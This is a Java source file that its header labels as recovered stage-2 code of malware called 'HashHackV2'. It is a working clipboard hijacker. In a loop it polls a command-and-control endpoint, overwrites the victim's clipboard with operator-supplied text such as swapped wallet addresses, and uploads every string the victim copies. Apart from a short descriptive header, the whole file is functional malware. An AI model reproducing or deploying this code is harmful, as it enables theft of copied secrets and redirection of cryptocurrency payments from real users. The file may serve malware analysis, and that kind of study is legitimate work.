package dev.jnic.rt;

/**
 * RECOVERED SOURCE - HashHackV2 stage 2 (dev.jnic.rt)
 *
 * Two-way clipboard channel (classic clipper primitive):
 *   - every 1.5 s (while Features.master) GETs api/clip?campaign=<id>;
 *     a non-empty {"set":"..."} response is written INTO the victim's clipboard
 *     (remote clipboard injection - the operator can overwrite copied wallet
 *     addresses etc. on demand)
 *   - any locally-copied string is POSTed back to api/clip (clipboard theft)
 */
final class ClipboardSync {

    private ClipboardSync() {
    }

    static void run(String c2, String campaign) {
        java.awt.datatransfer.Clipboard clip = java.awt.Toolkit.getDefaultToolkit().getSystemClipboard();
        String last = "";
        while (true) {
            try {
                while (!Features.master) Thread.sleep(1500);

                String cfg = Features.HTTP.send(java.net.http.HttpRequest.newBuilder(
                        java.net.URI.create(Features.base(c2) + "api/clip?campaign=" + Features.enc(campaign)))
                        .GET().timeout(java.time.Duration.ofSeconds(5)).build(),
                        java.net.http.HttpResponse.BodyHandlers.ofString()).body();
                String set = field(cfg, "set");
                if (set != null && !set.isEmpty()) {
                    clip.setContents(new java.awt.datatransfer.StringSelection(set), null);
                    last = set;
                    post(c2, campaign, last);
                }
                if (clip.isDataFlavorAvailable(java.awt.datatransfer.DataFlavor.stringFlavor)) {
                    String cur = (String) clip.getData(java.awt.datatransfer.DataFlavor.stringFlavor);
                    if (cur != null && !cur.equals(last)) {
                        last = cur;
                        post(c2, campaign, cur);
                    }
                }
            } catch (Throwable ignored) {
            }
            try { Thread.sleep(1500); } catch (InterruptedException e) { return; }
        }
    }

    private static void post(String c2, String campaign, String text) {
        try {
            Features.HTTP.send(java.net.http.HttpRequest.newBuilder(
                    java.net.URI.create(Features.base(c2) + "api/clip?campaign=" + Features.enc(campaign)))
                    .header("Content-Type", "text/plain; charset=utf-8")
                    .POST(java.net.http.HttpRequest.BodyPublishers.ofString(text,
                            java.nio.charset.StandardCharsets.UTF_8))
                    .timeout(java.time.Duration.ofSeconds(8)).build(),
                    java.net.http.HttpResponse.BodyHandlers.discarding());
        } catch (Throwable ignored) {}
    }

    private static String field(String json, String key) {
        int i = json.indexOf("\"" + key + "\":\"");
        if (i < 0) return null;
        int start = i + key.length() + 4;
        StringBuilder sb = new StringBuilder();
        for (int j = start; j < json.length(); j++) {
            char c = json.charAt(j);
            if (c == '\\' && j + 1 < json.length()) { sb.append(json.charAt(++j)); continue; }
            if (c == '"') break;
            sb.append(c);
        }
        return sb.toString();
    }
}
